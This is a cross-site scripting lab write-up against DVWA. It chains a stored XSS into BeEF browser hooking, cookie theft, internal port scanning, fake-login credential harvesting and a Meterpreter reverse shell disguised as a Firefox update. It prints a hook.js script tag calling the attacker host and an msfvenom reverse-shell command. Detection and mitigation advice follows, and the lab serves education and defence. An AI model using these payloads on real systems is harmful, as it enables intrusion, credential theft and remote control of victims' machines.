# You Had Me at Alert()

A Cross Site Scripting lab to show just how powerful it can be.

## Table of Contents

1. Overview
2. Lab Environment
3. Attack Techniques
    - 3.1 Stored XSS Injection
    - 3.2 Browser Hooking via BeEF
    - 3.3 Cookie Theft & Session Hijacking
    - 3.4 Social Network Session Detection
    - 3.5 Internal Port Scanning via Hooked Browser
    - 3.6 Credential Harvesting via Fake Login Dialog
    - 3.7 Payload Delivery & Meterpreter Shell
4. Complete Attack Chain
5. Detection Opportunities
6. Mitigation Strategies
7. Conclusion
8. References

---

## 1. Overview

This lab demonstrates how a single stored XSS vulnerability can be weaponized into a full attack chain — from a script tag in a guestbook to a root Meterpreter shell — using the Browser Exploitation Framework (BeEF) and Metasploit.

Cross-Site Scripting is frequently dismissed as low severity. This lab exists to show exactly why that is wrong. Once a browser is hooked, the attacker operates from within a trusted origin with access to cookies, session state, internal network topology, and social engineering vectors — all without triggering a single browser security warning.

The objective was to demonstrate the full impact of a stored XSS vulnerability through a documented kill chain: initial injection, C2 establishment, reconnaissance, credential access, and system compromise.

---

## 2. Lab Environment

| System             | Role                                     | IP Address    |
| ------------------ | ---------------------------------------- | ------------- |
| Parrot Security OS | Attacker / BeEF C2 / Metasploit listener | 192.168.86.92 |
| DVWA               | Vulnerable target web application        | 192.168.86.92 |

| Tool                  | Purpose                                                 |
| --------------------- | ------------------------------------------------------- |
| DVWA                  | Deliberately vulnerable web application (target)        |
| BeEF                  | Browser Exploitation Framework — C2 for hooked browsers |
| Metasploit / msfvenom | Payload generation and reverse shell handler            |
| MariaDB               | Backend database storing injected XSS payloads          |

---

## 3. Attack Techniques

---

### 3.1 Stored XSS Injection

**Objective**

Inject a persistent JavaScript payload into the DVWA guestbook that executes silently in the browser of every subsequent visitor.

**Method**

A BeEF hook script tag was injected into the Message field of the DVWA guestbook at the Low security level. No input sanitization or output encoding was present. The payload was stored in MariaDB and executed automatically on every page load without any further attacker interaction.

```html
<script src="http://192.168.86.92:3000/hook.js"></script>
```

Unlike reflected XSS — which requires tricking a victim into clicking a crafted link — stored XSS executes for every visitor automatically, making it significantly more dangerous and scalable.

**Evidence**

![XSS Injection](screenshots/xss-injection.png)

📄 [Stored XSS Injection Write-up → stored-xss-injection.md](attacks/stored-xss-injection.md)

---

### 3.2 Browser Hooking via BeEF

**Objective**

Establish a persistent C2 channel inside the victim's browser using the injected hook script.

**Method**

When the victim browser loaded the guestbook page, it fetched and executed `hook.js` from the BeEF server. The script ran silently with no visible indication to the victim and established a persistent polling connection to the BeEF C2. BeEF automatically fingerprinted the browser and exposed OS, browser version, hook URL, and victim IP without any additional commands.

**Evidence**

![BeEF Hooked Browser](screenshots/beef-hooked-browser.png)

📄 [Browser Hooking Write-up → browser-hooking.md](attacks/browser-hooking.md)

---

### 3.3 Cookie Theft & Session Hijacking

**Objective**

Extract session cookies from the hooked browser and attempt session hijacking.

**Method**

BeEF's Get Cookie module was executed against the hooked browser, returning all cookies for the DVWA origin. A session hijack was then attempted using the stolen `PHPSESSID` value via the browser console in an incognito session.

**Result**

```
security=low
PHPSESSID=7503c12c49d7cfecb6b6dfe736086f8c
```

The hijack was mitigated by the `HttpOnly` flag on `PHPSESSID`. However, the `security=low` cookie — which lacked HttpOnly protection — was fully readable and modifiable via JavaScript, exposing application state to the attacker.

**Evidence**

![Cookie Theft](screenshots/cookie-theft.png)

📄 [Stealing Cookies Write-up → cookie-theft.md](attacks/cookie-theft.md)

---

### 3.4 Social Network Session Detection

**Objective**

Determine which social platforms the victim is currently authenticated to without reading cookies or credentials.

**Method**

BeEF's Detect Social Networks module made requests from the victim browser to known authenticated endpoints. Timing differences in responses reveal whether an active session exists — bypassing HttpOnly protections entirely.

**Result**

```
Twitter / X — authenticated session detected
Gmail       — not authenticated
Facebook    — not authenticated
```

An active Twitter session was confirmed via timeout response, enabling targeted social engineering without any direct credential access.

**Evidence**

📄 [Social Network Recon Write-up → social-network-recon.md](attacks/social-network-recon.md)

---

### 3.5 Internal Port Scanning via Hooked Browser

**Objective**

Use the hooked browser as a network scan proxy to reach internal hosts and ports unreachable from the attacker's machine.

**Method**

BeEF's Fetch Port Scanner module used the browser's Fetch API to probe internal ports. Because requests originate from the victim's browser on the internal network, they bypass perimeter firewalls and network segmentation entirely.

**Result**

```
Port 80   — OPEN (DVWA / nginx)
Port 3306 — OPEN (MariaDB)
```

Port 3306 is a significant standalone finding. A database port exposed on the same host as the web application with no network segmentation represents a direct path to full database exfiltration in a real engagement.

Additionally, DNS Enumeration loaded **112 hostnames** from the victim browser's DNS resolver context — providing internal network intelligence without any direct attacker network access.

**Evidence**

![Port Scan](screenshots/port-scan.png)

📄 [Internal Port Scan Write-up → internal-port-scan.md](attacks/internal-port-scan.md)

---

### 3.6 Credential Harvesting via Fake Login Dialog

**Objective**

Harvest plaintext credentials by injecting a convincing fake authentication dialog into the victim's active browser session.

**Method**

BeEF's Pretty Theft module injected a fake "Facebook Session Timed Out" dialog overlaying the DVWA page. The dialog appeared on a legitimate domain with no browser warning triggered, prompting the victim to re-enter credentials that were transmitted directly to the BeEF C2.

| Traditional Phishing         | BeEF Pretty Theft               |
| ---------------------------- | ------------------------------- |
| Victim must click a link     | No link required                |
| Suspicious domain in URL bar | Legitimate domain shown         |
| Browser may flag as phishing | No browser warning triggered    |
| Requires email delivery      | Delivered silently via XSS hook |

**Evidence**

![Pretty Theft](screenshots/pretty-theft-facebook.png)

📄 [Credential Harvesting Write-up → credential-harvesting.md](attacks/credential-harvesting.md)

---

### 3.7 Payload Delivery & Meterpreter Shell

**Objective**

Escalate from browser control to full system compromise via social engineering payload delivery.

**Method**

A Linux ELF reverse shell payload was generated with msfvenom, staged via Python HTTP server, and delivered to the victim browser using BeEF's Fake Notification Bar module — presenting a convincing "Firefox update required" prompt. Upon execution, the payload connected back to a Metasploit handler.

```bash
msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=192.168.86.92 LPORT=4444 -f elf -o /tmp/update.bin
```

Note: All available Metasploit browser exploit modules target Firefox versions 1.5–17. None are effective against modern Firefox, reflecting a decade of browser security hardening through sandboxing, ASLR, and CSP enforcement. Payload delivery relied on social engineering — consistent with how real-world attackers operate against modern browsers.

**Result**

```
[*] Meterpreter session 1 opened
meterpreter > getuid
Server username: root
```

**Evidence**

![Meterpreter Shell](screenshots/meterpreter-shell.png)

📄 [Payload Delivery Write-up → payload-delivery.md](attacks/payload-delivery.md)

---

## 4. Complete Attack Chain

```
Stored XSS Injection (DVWA Guestbook)
        ↓
hook.js loaded → BeEF C2 established
        ↓
Cookie theft → session hijack attempted
        ↓
Social network recon → Twitter session confirmed
        ↓
Internal port scan → port 3306 exposed
        ↓
Pretty Theft → credentials harvested
        ↓
Fake Notification Bar → update.bin delivered
        ↓
Victim executes binary
        ↓
Reverse TCP → Meterpreter session → root
```

One script tag in a guestbook. Root shell at the end.

---

## 5. Detection Opportunities

- Unexpected outbound JavaScript requests to external IPs on non-standard ports (3000, 4444)
- Repeated polling connections from browser processes to unknown hosts
- `hook.js` appearing in HTTP request logs from internal hosts
- Unusual fetch requests to internal IP ranges originating from a web application
- Outbound ELF binary download followed by execution and reverse TCP connection
- Authentication events from unexpected IPs using recently issued session tokens

---

## 6. Mitigation Strategies

- Encode all user-supplied output using context-aware HTML entity encoding — prevent XSS at the source
- Implement Content Security Policy with `script-src 'self'` and `connect-src 'self'` to block external script loading and unauthorized fetch requests
- Set `HttpOnly` and `Secure` flags on all session cookies
- Set `SameSite=Strict` to prevent cross-site request forgery
- Bind MariaDB to localhost only (`bind-address = 127.0.0.1`) and implement host-based firewall rules blocking port 3306 externally
- Separate web and database tiers onto isolated network segments
- Implement application whitelisting to block execution of unsigned binaries
- Deploy network egress filtering to block unexpected outbound connections from user workstations
- Implement phishing-resistant MFA — stolen credentials alone are insufficient to authenticate
- Run web services and browsers as non-privileged users — root execution amplifies impact significantly

---

## 7. Conclusion

This lab demonstrates that XSS is not just an `alert(1)`. A single stored XSS vulnerability provided a persistent foothold in the victim browser, enabling cookie theft, internal network reconnaissance, credential harvesting, and ultimately a root Meterpreter shell — all without exploiting any additional vulnerability beyond the initial injection point.

The attack chain required no browser exploits, no zero-days, and no elevated network access. It required one unsanitized input field and a victim who clicked a fake update prompt.

---

## 8. References

- OWASP XSS Prevention Cheat Sheet
- BeEF Project Documentation
- Metasploit Framework Documentation
- DVWA Project Documentation
- Mozilla Content Security Policy Documentation

---

🔗 [View full lab repository → github.com/tgrahamcodes/security-labs](https://github.com/tgrahamcodes/security-labs)
